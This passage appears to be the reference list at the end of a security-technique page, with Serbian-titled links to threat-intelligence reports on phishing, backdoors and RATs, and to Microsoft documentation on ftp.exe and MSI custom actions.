- [10] [Microsoft Security Blog – akteri pretnji koriste poresku sezonu za sprovođenje fišing kampanja s poreskom tematikom](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – lanac isporuke UAT-11587 i zadnja vrata Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs – BITTER proširuje svoj arsenal pomoću PapRAT-a](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn – ftp komanda](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS – Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn – prilagođeni tip radnje 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Опције обраде повратне вредности прилагођене радње](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Горбаг: Орци на граници (бели документ)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - Горбаг: Орци на граници прикупљају обавештајне податке из Украјине](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
